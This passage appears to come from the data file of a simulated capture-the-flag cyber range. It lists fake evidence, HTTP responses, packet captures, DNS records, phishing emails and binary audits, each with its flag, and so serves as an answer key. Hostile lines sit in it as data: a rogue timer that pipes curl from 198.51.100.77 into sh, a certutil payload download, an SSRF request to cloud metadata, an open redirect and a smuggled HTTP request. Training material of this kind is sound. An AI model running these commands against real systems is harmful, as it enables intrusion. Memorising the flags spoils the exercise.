        "APP_ENV=production",
        "VAULT_FOOTHOLD_B64=RlN7VkFVTFRfRk9PVEhPTERfMDF9",
        "# Remediation: chmod 400 ~/.env"
      ]
    },
    "/lab/evidence/lab_api_swagger.json": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "{ \"openapi\": \"3.1.0\", \"info\": { \"title\": \"lab-api-03 Billing API (CTF-124)\" },",
        "  \"servers\": [{ \"url\": \"http://10.10.20.22:8443\" }],",
        "  \"paths\": {",
        "    \"/api/v1/health\": { \"get\": { \"security\": [] } },",
        "    \"/api/v1/internal/invoices\": { \"get\": { \"summary\": \"UNAUTHENTICATED LEAK — Try curl http://10.10.20.22:8443/api/v1/internal/invoices?id=1001\" } }",
        "  } }"
      ]
    },
    "/lab/evidence/lab_api_trace.http": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "GET /api/v1/internal/invoices?id=1001 HTTP/2",
        "Host: lab-api-03.fs.local",
        "X-Caller-User-Id: 1042  # Requested invoice #1001 belongs to another tenant!",
        "--- RESPONSE 200 OK ---",
        "X-BOLA-Artifact-Hex: 46537b4150495f424f4c415f504154434845447d",
        "# Decode with: hex2txt <hex>"
      ]
    },
    "/lab/evidence/lab_cloud_iam.json": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "{ \"Version\": \"2012-10-17\", \"Statement\": [{",
        "  \"Sid\": \"OverPermissiveBucketRole-CTF-127\",",
        "  \"Effect\": \"Allow\",",
        "  \"Action\": \"s3:*\",",
        "  \"Resource\": \"*\",",
        "  \"AuditFlag\": \"FS{IAM_WILDCARD_S3}\"",
        "}] }"
      ]
    },
    "/lab/evidence/lab_k8s_pod.yaml": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "apiVersion: v1",
        "kind: Pod",
        "metadata: { name: \"lab-k8s-07-audit-pod\" }",
        "spec:",
        "  containers:",
        "    - name: worker",
        "      securityContext: { privileged: true, readOnlyRootFilesystem: false }",
        "  volumes:",
        "    - name: node-root",
        "      hostPath: { path: \"/\" }"
      ]
    },
    "/lab/evidence/lab_soc_edr.log": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "2027-01-02T06:14:02Z [EDR-SENSOR] host=lab-soc-10.fs.local severity=CRITICAL",
        "parent=w3wp.exe -> child=certutil.exe args=\"-urlcache -split -f https://cdn.invalid/stage.bin\" tag=FS{LOLBIN_CERTUTIL}",
        "exfil_dns_hex=3d3048564f564653666856525146305844393055374e6c52",
        "# Chain: hex2txt -> rev -> b64dec! Then contain host via: isolate lab-soc-10"
      ]
    },
    "/lab/evidence/evtx_security.log": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "2027-01-02T07:01:12Z EventID=4624 LogonType=10 Account=svc_backup SrcIP=10.10.25.88 Tag=FS{EVTX_4624_RDP}",
        "2027-01-02T07:01:45Z EventID=4769 ServiceName=MSSQLSvc/db01 EncType=0x17(RC4) Account=j.smith Tag=FS{KERBEROAST_4769}",
        "2027-01-02T07:02:19Z EventID=4662 TargetAccount=krbtgt Warning=\"Potential Golden Ticket Forgery\" Tag=FS{KRBTGT_TWICE_RESET}"
      ]
    },
    "/lab/evidence/yara_sigma_soc.txt": {
      "mode": "0444",
      "owner": "ctf",
      "lines": [
        "--- RULE #1 [BINARY FILE MATCHER] ---",
        "rule FS_Phantom_ELF { strings: $a = { 7F 45 4C 46 } $b = \"xmr_beacon\" condition: $a at 0 and $b } // ENGINE=YARA FLAG=FS{YARA_ELF_RULE}",
        "--- RULE #2 [SIEM YAML LOG MATCHER] ---",
        "title: Web Worker Spawning Bash | logsource: { product: linux, service: auditd } | detection: { sel: { parent: nginx, child: bash } } # ENGINE=SIGMA FLAG=FS{SIGMA_SIEM_YAML}",
        "--- RULE #3 [MITRE ATT&CK MAPPING] ---",
        "T1486=FS{MITRE_T1486_ENC} | T1566=FS{MITRE_T1566_PHISH} | T1003=FS{MITRE_T1003_CREDS} | T1055=FS{MITRE_T1055_INJ} | T1059=FS{MITRE_T1059_SCRIPT}"
      ]
    }
  },
  "httpDirs": {
    "10.10.14.11": [
      "/index.html (200)",
      "/robots.txt (200)",
      "/backup/lab_vault_env.bak (200)",
      "/headers-audit (200)",
      "/login (200)"
    ],
    "10.10.20.22": [
      "/api/v1/health (200)",
      "/swagger.json (200)",
      "/api/v1/internal/invoices?id=1001 (200)",
      "/api/public/comments (200)"
    ],
    "10.10.30.33": [
      "/fetch?url=http://169.254.169.254/latest/meta-data/ (200)",
      "/iam-policy.json (200)",
      "/s3-bucket-acl (200)"
    ],
    "10.10.35.60": [
      "/ (200)",
      "/cdn-cache-test (200)",
      "/account/settings/avatar.css (200)"
    ],
    "10.10.50.90": [
      "/.git/HEAD (200)",
      "/graphql (200)",
      "/forgot-password (200)",
      "/api/me (200)",
      "/uploads/avatar.svg (200)",
      "/api/mongo-login (200)",
      "/logout?next=https://evil.test (302)",
      "/debug/trace (500)",
      "/static/app.bundle.js (200)",
      "/reset?token=4819 (200)",
      "/api/cart (200)"
    ]
  },
  "httpRoutes": {
    "http://10.10.14.11/": {
      "status": "200 OK",
      "headers": [
        "Server: nginx/1.26.2 (version exposed!)",
        "Set-Cookie: fs_sess=eyJ1aWQiOjF9; Path=/   [MISSING HttpOnly, Secure, SameSite!]",
        "X-Audit-Missing: Strict-Transport-Security, Content-Security-Policy, X-Frame-Options",
        "X-Header-Flag: FS{HDR_AUDIT_1411}"
      ],
      "body": [
        "<html><title>lab-vault-01</title><body><h1>FS Vault Staging</h1><!-- Check /robots.txt or run dirb 10.10.14.11 --></body></html>"
      ]
    },
    "http://10.10.14.11/robots.txt": {
      "status": "200 OK",
      "headers": [
        "Content-Type: text/plain"
      ],
      "body": [
        "User-agent: *",
        "Disallow: /backup/lab_vault_env.bak",
        "# Recon tip: curl http://10.10.14.11/backup/lab_vault_env.bak"
      ]
    },
    "http://10.10.14.11/backup/lab_vault_env.bak": {
      "status": "200 OK",
      "headers": [
        "Content-Type: text/plain"
      ],
      "body": [
        "APP_ENV=production",
        "VAULT_FOOTHOLD_B64=RlN7VkFVTFRfRk9PVEhPTERfMDF9",
        "DB_HOST=127.0.0.1"
      ]
    },
    "http://10.10.20.22/swagger.json": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "{ \"openapi\": \"3.1.0\", \"paths\": { \"/api/v1/internal/invoices\": { \"get\": { \"auth\": \"NONE\", \"flag\": \"FS{SWAGGER_LEAK_2022}\" } } } }"
      ]
    },
    "http://10.10.20.22/api/v1/internal/invoices?id=1001": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json",
        "X-BOLA-Artifact-Hex: 46537b4150495f424f4c415f504154434845447d"
      ],
      "body": [
        "{ \"invoiceId\": 1001, \"owner\": \"tenant_alpha\", \"caller\": \"tenant_1042\", \"warning\": \"BOLA/IDOR OWNERSHIP BYPASS\" }"
      ]
    },
    "http://10.10.20.22/api/public/comments": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "[{ \"user\": \"alice\", \"comment\": \"Hello\", \"passwordHash\": \"$2b$12$LEAKED\", \"mfaSecret\": \"JBSWY3DPEHPK3PXP\", \"auditFlag\": \"FS{API3_EXCESS_DATA}\" }]"
      ]
    },
    "http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/": {
      "status": "200 OK",
      "headers": [
        "Content-Type: text/plain",
        "X-IMDS-Version: v1-VULNERABLE"
      ],
      "body": [
        "iam/security-credentials/lab-cloud-role",
        "AccessKeyId: AKIA_LAB_SIM_ONLY",
        "AuditFlag: FS{SSRF_IMDSV1_BLOCK}"
      ]
    },
    "http://10.10.30.33/s3-bucket-acl": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "{ \"Bucket\": \"fs-lab-archive\", \"ACL\": \"http://acs.amazonaws.com/groups/global/AllUsers\", \"Permission\": \"READ\", \"Flag\": \"FS{S3_ACL_PUBLIC_33}\" }"
      ]
    },
    "http://10.10.35.60/": {
      "status": "200 OK",
      "headers": [
        "X-Cache: HIT",
        "X-Unkeyed-Reflect: X-Forwarded-Host -> <script src=\"https://{HOST}/app.js\">",
        "X-Cache-Flag: FS{CACHE_POISON_XFH}"
      ],
      "body": [
        "<html><body>Edge CDN Cache Demo — Fix live: patch cache no-store</body></html>"
      ]
    },
    "http://10.10.35.60/account/settings/avatar.css": {
      "status": "200 OK",
      "headers": [
        "CF-Cache-Status: HIT (PUBLIC!)",
        "Cache-Control: public, max-age=86400"
      ],
      "body": [
        "<!-- PRIVATE PROFILE HTML CACHED AS .CSS! -->",
        "User: analyst@fs.local | API_KEY_MASKED | AuditFlag: FS{CACHE_DECEPT_3560}"
      ]
    },
    "http://10.10.50.90/.git/HEAD": {
      "status": "200 OK",
      "headers": [
        "Content-Type: text/plain"
      ],
      "body": [
        "ref: refs/heads/main",
        "# EXPOSED .git DIRECTORY! Flag: FS{GIT_HEAD_EXPOSED_90} — Fix live: patch nginx deny-git"
      ]
    },
    "http://10.10.50.90/graphql": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "{ \"data\": { \"__schema\": { \"types\": [\"Query\", \"Mutation\", \"InternalAdminReset\"] } }, \"auditFlag\": \"FS{GQL_INTROSPECT_90}\" }"
      ]
    },
    "http://10.10.50.90/forgot-password": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "{ \"sentResetLink\": \"https://<REFLECTED-HOST-HEADER>/reset?tok=9918\", \"auditFlag\": \"FS{HOST_HDR_POISON_90}\" }"
      ]
    },
    "http://10.10.50.90/api/me": {
      "status": "200 OK",
      "headers": [
        "Access-Control-Allow-Origin: https://untrusted.test",
        "Access-Control-Allow-Credentials: true",
        "X-CORS-Audit: FS{CORS_REFLECT_CREDS}"
      ],
      "body": [
        "{ \"user\": \"analyst\", \"warning\": \"Reflected arbitrary Origin with Allow-Credentials: true!\" }"
      ]
    },
    "http://10.10.50.90/uploads/avatar.svg": {
      "status": "200 OK",
      "headers": [
        "Content-Type: image/svg+xml",
        "Content-Disposition: inline (UNSAFE!)"
      ],
      "body": [
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><!-- Embedded script risk! Fix live: patch svg attachment | FS{SVG_INLINE_90} --></svg>"
      ]
    },
    "http://10.10.50.90/static/app.bundle.js": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/javascript"
      ],
      "body": [
        "const STORAGE_SECRET = \"FS_LEAKED_KEY_9042\"; // AUDIT: Revoke & rotate FIRST! Flag: FS{JS_BUNDLE_KEY_9042}"
      ]
    },
    "http://10.10.50.90/debug/trace": {
      "status": "500 Internal Server Error",
      "headers": [
        "Content-Type: text/plain"
      ],
      "body": [
        "Error: SQLITE_ERROR at /opt/app/db.js:42 (DEBUG=true LEAKED!)",
        "AUDIT_FLAG: FS{DEBUG_STACK_500}"
      ]
    },
    "http://10.10.50.90/logout?next=https://evil.test": {
      "status": "302 Found",
      "headers": [
        "Location: https://evil.test",
        "X-Audit-Flag: FS{OPEN_REDIR_302}"
      ],
      "body": [
        "Redirecting to unvalidated external URL... Fix live: patch redirect relative"
      ]
    },
    "http://10.10.50.90/api/mongo-login": {
      "status": "200 OK",
      "headers": [
        "Content-Type: application/json"
      ],
      "body": [
        "{ \"warning\": \"NoSQL $ne operator bypassed auth!\", \"auditFlag\": \"FS{NOSQL_NE_BYPASS}\" }"
      ]
    }
  },
  "pcaps": {
    "dns_exfil.pcap": [
      "00:00:01.012 IP 10.10.24.14.53102 > 198.51.100.53.53: UDP DNS Q? 46537b444e53.01.exfil.fs.local. (TXT)",
      "00:00:01.245 IP 10.10.24.14.53104 > 198.51.100.53.53: UDP DNS Q? 5f54554e4e45.02.exfil.fs.local. (TXT)",
      "00:00:01.501 IP 10.10.24.14.53109 > 198.51.100.53.53: UDP DNS Q? 4c5f35337d.03.exfil.fs.local. (TXT)",
      "# Combine leftmost hex labels 01+02+03 and run: hex2txt 46537b444e535f54554e4e454c5f35337d"
    ],
    "syn_xmas.pcap": [
      "00:01:02.110 IP 203.0.113.99.49152 > 10.10.14.11.22: Flags [S] seq=1001 win=1024 (SYN half-open scan burst)",
      "00:01:02.111 IP 10.10.14.11.22 > 203.0.113.99.49152: Flags [R.] ack=1002",
      "00:01:04.512 IP 203.0.113.99.49200 > 10.10.14.11.445: Flags [FPU] (FIN+PSH+URG Xmas probe!) tag=FS{PCAP_XMAS_FPU}",
      "00:01:04.600 IP 203.0.113.99.49201 > 10.10.14.11.3389: Flags [S] (RDP scan on 3389) tag=FS{PCAP_SYN_3389}"
    ],
    "arp_mitm.pcap": [
      "00:02:10.001 ARP Reply 192.168.1.1 is-at 00:1a:2b:3c:4d:5e (Legitimate Gateway)",
      "00:02:10.450 ARP Reply 192.168.1.1 is-at de:ad:be:ef:13:37 (SPOOFED DUPLICATE MAC!)",
      "00:02:11.902 ARP Reply 192.168.1.1 is-at de:ad:be:ef:13:37 (Gratuitous ARP poisoning)",
      "# Attacker rogue MAC: de:ad:be:ef:13:37  |  FLAG: FS{ARP_MITM_DEADBEEF}"
    ],
    "tls_c2.pcap": [
      "00:03:00.011 TLSv1.3 ClientHello SNI=update-cdn.fs.local Cipher=TLS_AES_256_GCM_SHA384 PQC_Group=X25519MLKEM768",
      "00:03:00.044 TLSv1.3 ServerHello Cert_SAN=*.fs.local JA4=t13d1516h2_8daaf6152771_e5627efa2ab1",
      "00:03:00.099 TLSv1.2 LEGACY_DOWNGRADE Cipher=TLS_RSA_WITH_RC4_128_SHA Host=10.10.35.60 FLAG=FS{TLS13_PQC_JA4}"
    ],
    "kerberos_ad.pcap": [
      "00:04:12.100 KRB5 TGS-REQ cname=j.smith sname=MSSQLSvc/lab-ad-04.fs.local etype=23(0x17 RC4-HMAC)",
      "00:04:12.109 KRB5 TGS-REQ cname=j.smith sname=HTTP/intranet.fs.local etype=23(0x17 RC4-HMAC)",
      "00:04:12.118 KRB5 TGS-REQ cname=j.smith sname=CIFS/filesrv.fs.local etype=23(0x17 RC4-HMAC)",
      "# 38 RC4 TGS requests in 4 seconds -> Kerberoasting! EventID=4769  |  FLAG: FS{KRB_RC4_0X17}"
    ],
    "http_smuggle.pcap": [
      "00:05:22.001 POST / HTTP/1.1 | Host: 10.10.35.60 | Content-Length: 44 | Transfer-Encoding: chunked",
      "00:05:22.002 [CL.TE DESYNC] Smuggled prefix: \"GET /admin-flag HTTP/1.1\\r\\nX-Smug: FS{CLTE_HTTP2_FIX}\"",
      "# Fix live: patch smuggle http2"
    ]
  },
  "dnsZones": {
    "mirage.fs.local": [
      "mirage.fs.local.           300 IN A     10.10.14.11",
      "mirage.fs.local.           300 IN TXT   \"v=spf1 ip4:203.0.113.42 ~all | FLAG=FS{OSINT_SPF_42}\"",
      "selector1._domainkey.mirage.fs.local. 300 IN TXT \"v=DKIM1; k=ed25519; p=FS_KEY_2027 | FLAG=FS{OSINT_DKIM_ED}\"",
      "_dmarc.mirage.fs.local.    300 IN TXT   \"v=DMARC1; p=reject; rua=mailto:sec@mirage.fs.local | FLAG=FS{OSINT_DMARC_REJ}\"",
      "shadow-ops.mirage.fs.local. 60 IN TXT   \"AXFR_LEAK: FS{DNS_AXFR_ZONE_99}\""
    ],
    "promo.company.fs.local": [
      "promo.company.fs.local.    300 IN CNAME deleted-app-8821.cloud-host.invalid.  # DANGLING CNAME -> SUBDOMAIN TAKEOVER!",
      "promo.company.fs.local.    300 IN TXT   \"AUDIT_FLAG=FS{DANGLING_CNAME_8821}\""
    ],
    "c2-sync.fs.local": [
      "c2-sync.fs.local.          60  IN TXT   \"RlN7T1NJTlRfRE5TX1RYVF9CNjR9\"",
      "ns1.c2-sync.fs.local.      60  IN A     198.51.100.77"
    ],
    "gov-portal.fs.local": [
      "gov-portal.fs.local.       300 IN A     10.10.35.60",
      "gov-portal.fs.local.       300 IN CAA   0 issue \"letsencrypt.org\"  # Restricts rogue CA issuance! FLAG=FS{GOV_CAA_LOCK_269}",
      "gov-portal.fs.local.       300 IN DS    44102 13 2 9F8A7B...       # DNSSEC Signed Zone! FLAG=FS{GOV_DNSSEC_44102}",
      "gov-portal.fs.local.       300 IN TXT   \"hsts=max-age=63072000; includeSubDomains; preload\""
    ]
  },
  "emails": {
    "phishing_gov.eml": [
      "=== [ANTI-PHISHING EMAIL HEADER FORENSICS :: phishing_gov.eml] ===",
      "From: \"National Tax Refund Desk\" <alerts@tax-portal-gov.fs.local>",
      "Return-Path: <bounce@xn--gov-portl-02a.invalid>   [CRITICAL — Punycode Homograph Lookalike Domain!]",
      "Received: from mail.scam-relay.invalid (203.0.113.211) by mx.citizen.fs.local",
      "Authentication-Results: spf=fail (203.0.113.211 not authorized); dkim=none; dmarc=fail action=quarantine",
      "Phishing-URL: https://xn--gov-portl-02a.invalid/claim-refund?tok=RlN7UEhJU0hfUFVOWUNPREVfMjUxfQ==",
      "DEFENSE: Report originating IP 203.0.113.211 + Punycode domain to CERT & run \"ufw deny from 203.0.113.211\"!"
    ],
    "scam_bank.eml": [
      "=== [ANTI-SCAM BANKING FRAUD HEADER FORENSICS :: scam_bank.eml] ===",
      "From: \"Urgent Account Suspension\" <security@my-bank-alert.invalid>",
      "Reply-To: fraud-collector@proton-drop.invalid   [CRITICAL — Reply-To Hijack Mismatch!]",
      "X-Originating-IP: [198.51.100.144]",
      "Body-Excerpt: \"Click within 10 minutes and enter your 6-digit SMS OTP or lose access!\"",
      "Embedded-Tracker-Hex: 46537b5343414d5f4f54505f50484953485f3235327d",
      "DEFENSE: Never enter OTPs on emailed links — enable FIDO2 passkeys & sinkhole scam domain via \"patch dns sinkhole\"!"
    ],
    "bec_wire.eml": [
      "=== [BUSINESS EMAIL COMPROMISE (BEC) AUDIT :: bec_wire.eml] ===",
      "From: \"Chief Executive Officer\" <ceo@company-payro11.invalid>   [CRITICAL — Typosquatted \"11\" for \"ll\"!]",
      "Subject: URGENT CONFIDENTIAL WIRE TRANSFER — DO NOT CALL",
      "Authentication-Results: spf=softfail; dkim=fail; dmarc=fail",
      "Audit-IOC: FS{BEC_TYPOSQUAT_253} | Defense: Out-of-band phone callback + \"patch mail block-lookalike\""
    ]
  },
  "systemdTimers": [
    {
      "unit": "apt-daily.timer",
      "state": "active",
      "desc": "Daily Debian security updates",
      "rogue": false
    },
    {
      "unit": "fstrim.timer",
      "state": "active",
      "desc": "Weekly SSD discard maintenance",
      "rogue": false
    },
    {
      "unit": "rogue-sync.timer",
      "state": "active",
      "desc": "ExecStart=/bin/sh -c \"curl -s http://198.51.100.77/replant | sh\" # FS{SYSTEMD_PERSIST_262}",
      "rogue": true
    }
  ],
  "tlsCerts": {
    "lab-vault-01.fs.local": [
      "Subject : CN=lab-vault-01.fs.local, O=FuturisticSoftwares Cyber-Range",
      "Issuer  : CN=FS-Lab-Root-CA-2027 (ML-DSA-65 Hybrid)",
      "SANs    : DNS:lab-vault-01.fs.local, DNS:dev-hidden-9941.fs.local, DNS:vault-stage.fs.local",
      "CT-Log  : Serial=0x7F9A21C0 | Hidden SAN Flag: FS{CT_SAN_9941}"
    ],
    "lab-soc-10.fs.local": [
      "Subject : CN=lab-soc-10.fs.local, OU=Phantom-Meridian-Lab",
      "Issuer  : CN=Rogue-SelfSigned-Ops",
      "SANs    : DNS:c2-node-01.invalid, DNS:exfil-relay-77.invalid",
      "Comment : Shared Cert Fingerprint links all 5 lab incidents -> FS{TLS_PIVOT_77}"
    ]
  },
  "whoisRecords": {
    "185.220.101.45": [
      "inetnum : 185.220.101.0 - 185.220.101.255",
      "netname : LAB-EXIT-RELAY-SIM",
      "origin  : AS205100 (Authorized Cyber-Range Simulation ASN)",
      "abuse   : abuse@relay-sim.fs.local",
      "remarks : OSINT Correlation ID -> FS{ASN_205100_EXIT}"
    ],
    "198.51.100.77": [
      "inetnum : 198.51.100.0 - 198.51.100.255 (RFC 5737 TEST-NET-2)",
      "org-name: Phantom-Meridian-Sim-Host",
      "origin  : AS64512 (Private Lab ASN)",
      "handle  : OPS-HANDLE-4444 | OSINT Flag: FS{WHOIS_AS64512_77}"
    ]
  },
  "gitLogs": [
    "commit 9f41a2b (HEAD -> main) Author: dev-ops <ops@fs.local>  Date: Jan 02 2027  \"Remove accidental debug key from config\"",
    "commit 7c88d10                Author: dev-ops <ops@fs.local>  Date: Jan 01 2027  \"Init deploy\" -> DIFF +API_TOKEN=\"FS{GIT_HIST_7C88}\"",
    "commit 3a10e55                Author: analyst <sec@fs.local>  Date: Dec 30 2026  \"Add .gitignore for .env\""
  ],
  "reversing": {
    "license_check.elf": {
      "summary": "ELF64 stripped C binary — static license key verifier",
      "disasm": [
        "00001149 <check_serial>:",
        "  mov    eax, edi            ; arg1 = user_code (int)",
        "  imul   eax, eax, 0x3       ; eax = user_code * 3",
        "  add    eax, 0x2a           ; eax = (user_code * 3) + 42",
        "  cmp    eax, 0x165          ; compare against 0x165 (357 decimal)",
        "  jne    1168 <fail>",
        "  lea    rdi, [rip+0xeb0]    ; \"FS{REV_MATH_<decimal_user_code>}\"",
        "  ret"
      ],
      "pseudocode": [
        "int check_serial(int x) {",
        "  if ((x * 3) + 42 == 357) {",
        "    printf(\"FS{REV_MATH_%d}\\n\", x);  // Solve: 3x + 42 = 357 -> x = 105!",
        "    return 1;",
        "  }",
        "  return 0;",
        "}"
      ]
    },
    "xor_vault.bin": {
      "summary": "ELF64 static config decryptor — XOR loop over .rodata bytes",
      "disasm": [
        "00001200 <decrypt_flag>:",
        "  ; .rodata enc_bytes = 0b 1e 36 1f 08 1b 12 15 02 1f 12 79 09 30",
        "  mov    bl, 0x4d            ; single-byte XOR key = 0x4D",
        "  xor    byte ptr [rsi+rcx], bl",
        "  inc    rcx",
        "  cmp    rcx, 0xe",
        "  jl     1208 <loop>"
      ],
      "pseudocode": [
        "const enc = \"0b 1e 36 1f 08 1b 12 15 02 1f 12 79 09 30\";",
        "for (let i = 0; i < enc.length; i++) out[i] = enc[i] ^ 0x4D;",
        "// Use built-in: xor 0x4D <enc_hex>"
      ]
    },
    "obf_dropper.py": {
      "summary": "Obfuscated Python telemetry parser recovered from staging host",
      "disasm": [
        "LOAD_CONST  \"reversed_base64_stage\"",
        "LOAD_CONST  \"==QfWVkUfVERPNURUllQflFU7NlR\"",
        "SLICE       [::-1]",
        "CALL        base64.b64decode",
        "RETURN_VALUE"
      ],
      "pseudocode": [
        "import base64",
        "s = \"==QfWVkUfVERPNURUllQflFU7NlR\"",
        "flag = base64.b64decode(s[::-1]).decode()",
        "// Reverse first (\"rev\"), then Base64 decode (\"b64dec\")!"
      ]
    },
    "wasm_gate.wasm": {
      "summary": "WebAssembly module checking a 4-byte ASCII PIN via Caesar +9 & Atbash",
      "disasm": [
        "(func $verify (param $p i32) (result i32)",
        "  ;; expected_cipher = \"UQYE_FCOG\"",
        "  ;; pipeline: plaintext -> caesar(+9) -> atbash == expected_cipher",
        "  ;; reverse: atbash -> caesar(-9) -> wrap in FS{...}",
        ")"
      ],
      "pseudocode": [
        "const target = \"UQYE_FCOG\";",
        "// Invert LIFO: atbash <target> -> caesar -9 <out> -> FS{WASM_LOCK}"
      ]
    }
  },
  "binaries": {
    "legacy_auth.elf": {
      "checksec": [
        "RELRO           : Partial RELRO   [WEAK — GOT writable!]",
        "STACK CANARY    : No canary found [VULNERABLE — stack overflow undetected!]",
        "NX              : NX disabled     [VULNERABLE — executable stack!]",
        "PIE             : No PIE (0x400000 fixed base)",
        "AUDIT_FLAG      : FS{CHECKSEC_NO_CANARY_NX}",
        "HARDEN CMD      : patch compiler hardened-elf  (-fstack-protector-strong -Wl,-z,relro,-z,now -fPIE -pie)"
      ],
      "gdb": [
        "Frame layout of authenticate():",
        "  [rbp - 0x40] char username[48]  (48 bytes)",
        "  [rbp - 0x10] int  is_admin      (4 bytes, initialized to 0)",
        "  [rbp - 0x08] uint64_t saved_rbp (8 bytes)",
        "  [rbp + 0x00] uint64_t ret_addr  (8 bytes)",
        "DEFENSIVE AUDIT: Distance from username[0] (rbp-0x40) to is_admin (rbp-0x10) = 0x30 = 48 bytes!",
        "Unbounded gets(username) overwrites is_admin after 48 bytes -> Fix with fgets(username, sizeof(username), stdin)!",
        "AUDIT_FLAG: FS{STACK_OFFSET_48}"
      ]
    },
    "fmt_logger.elf": {
      "checksec": [
        "RELRO           : Full RELRO      [OK]",
        "STACK CANARY    : Canary found    [OK]",
        "NX              : NX enabled      [OK]",
        "PIE             : PIE enabled     [OK]",
        "SOURCE BUG      : printf(user_input);  <-- Uncontrolled format string (%x / %p leaks stack pointers!)",
        "SAFE FIX        : printf(\"%s\", user_input);  |  AUDIT_FLAG: FS{FMT_STR_SAFE_S}"
      ],
      "gdb": [
        "Breakpoint 1 at 0x5555555551a0 <log_event>",
        "  rdi = user_input (\"%p.%p.%p\")  <-- Passed directly as format argument to printf()!",
        "  Defensive Fix: Always supply an explicit literal format string printf(\"%s\", buf).",
        "  AUDIT_FLAG: FS{GDB_FMT_LITERAL}"
      ]
    },
    "alloc_calc.elf": {
      "checksec": [
        "RELRO           : Full RELRO      [OK]",
        "STACK CANARY    : Canary found    [OK]",
        "NX              : NX enabled      [OK]",
        "PIE             : PIE enabled     [OK]",
        "INT OVERFLOW BUG: uint16_t bytes = count * 4; // count=16385 -> 65540 wraps mod 65536 to 4 bytes!",
        "AUDIT_FLAG      : FS{INT16_WRAP_4BYTES}"
      ],
      "gdb": [
        "uint16_t max = 65535 (0xFFFF).",
        "Input count = 16385 -> count * 4 = 65540 -> 65540 % 65536 = 4 bytes allocated!",
        "Defensive Fix: Use checked arithmetic (__builtin_mul_overflow) or Rust checked_mul()!",
        "AUDIT_FLAG: FS{CHECKED_MUL_SAFE}"
      ]
    }
  },
  "stego": {
    "banner_exif.jpg": {
      "exif": [
        "File Name       : banner_exif.jpg",
        "MIME Type       : image/jpeg (FF D8 FF E0)",
        "Camera Model    : CyberDeck-Optics Mk4",
        "GPS Position    : Stripped (OPSEC Clean)",
        "User Comment    : RlN7RVhJRl9NRVRBX0I2NH0=",
        "Artist          : WhiteHatDev Lab Archive"
      ],
      "binwalk": [
        "0        0x0      JPEG image data, EXIF standard",
        "48120    0xBBF8   End of JPEG image (FF D9) — clean trailer"
      ],
      "lsb": "No LSB payload detected in banner_exif.jpg — inspect EXIF User Comment with \"exiftool banner_exif.jpg\"!"
    },
    "hud_trailer.png": {
      "exif": [
        "File Name       : hud_trailer.png",
        "MIME Type       : image/png (89 50 4E 47 0D 0A 1A 0A)",
        "Image Size      : 1200x630",
        "Comment         : Clean header — check trailing bytes after IEND with \"binwalk hud_trailer.png\"!"
      ],
      "binwalk": [
        "0        0x0      PNG image, 1200 x 630, 8-bit/color RGBA",
        "64210    0xFAD2   PNG IEND chunk (49 45 4E 44 AE 42 60 82)",
        "64222    0xFADE   Zip archive data appended after IEND -> extracted secret.txt: \"FS{PNG_IEND_CARVED}\""
      ],
      "lsb": "Trailer archive found via binwalk! Run \"binwalk hud_trailer.png\"."
    },
    "signal_lsb.png": {
      "exif": [
        "File Name: signal_lsb.png",
        "Dimensions: 512x512 RGBA",
        "Hint: Extract Red-channel LSB bit-plane via \"stego lsb signal_lsb.png\""
      ],
      "binwalk": [
        "0        0x0      PNG image, 512 x 512 — no appended archive"
      ],
      "lsb": "LSB Bit-Plane Extraction (R0,G0,B0): \"46537b4c53425f424954504c414e455f30317d\" -> decode via hex2txt!"
    },
    "memo_zwc.txt": {
      "exif": [
        "File Name: memo_zwc.txt",
        "Encoding: UTF-8 with anomalous U+200B / U+200C / U+200D zero-width characters!"
      ],
      "binwalk": [
        "0        0x0      UTF-8 text (contains 184 invisible zero-width codepoints)"
      ],
      "lsb": "Zero-Width Unicode Decoded Stream: \"FS{ZWC_INVISIBLE_TEXT}\""
    },
    "radar_audio.wav": {
      "exif": [
        "File Name       : radar_audio.wav",
        "Format          : RIFF WAVE PCM 44.1kHz",
        "Spectrogram Note: Morse tone at 18kHz -> \"... - . --. --- / .-- .- ...- .\"",
        "Hint            : Decode with \"morse-dec\" and wrap or submit directly!"
      ],
      "binwalk": [
        "0        0x0      RIFF WAVE audio",
        "128400   0x1F590  LIST/INFO chunk comment: \"FS{WAV_SPECTRO_18K}\""
      ],
      "lsb": "Inspect LIST/INFO chunk via \"binwalk radar_audio.wav\" or decode 18kHz Morse from \"exiftool radar_audio.wav\"!"
    }
  },
  "mobileHw": {
    "fintech_lab.apk": [
      "=== [APK STATIC MANIFEST & SMALI AUDIT :: fintech_lab.apk] ===",
      "Package         : dev.futuristicsoftwares.fintechlab",
      "android:debuggable=\"true\"   [HIGH — Disable in release builds!]",
      "android:allowBackup=\"true\"  [MEDIUM — Allows adb backup extraction!]",
      "<activity android:name=\".InternalVaultWebView\" android:exported=\"true\" />  [CRITICAL — Missing permission guard!]",
      "res/values/strings.xml -> api_pin_hash_b64 = \"RlN7QVBLX0VYUE9SVEVEX0ZBTFNFfQ==\"",
      "REMEDIATION     : patch android exported=false"
    ],
    "ios_wallet.plist": [
      "=== [iOS Info.plist & Keychain Security Audit :: ios_wallet.plist] ===",
      "<key>NSAllowsArbitraryLoads</key><true/>   [CRITICAL — Disables App Transport Security HTTPS enforcement!]",
      "<key>kSecAttrAccessible</key><string>kSecAttrAccessibleAlways</string>  [HIGH — Use WhenUnlockedThisDeviceOnly!]",
      "<key>LabAuditToken</key><string>SF{VBF_NGF_FGEVPG}</string>  (ROT13 encoded!)"
    ],
    "router_fw_v2.bin": [
      "=== [HARDWARE FIRMWARE BINWALK & UART AUDIT :: router_fw_v2.bin] ===",
      "0x000000  u-boot bootloader header (MIPS32 big-endian)",
      "0x040000  Squashfs filesystem, little endian, rootfs extracted",
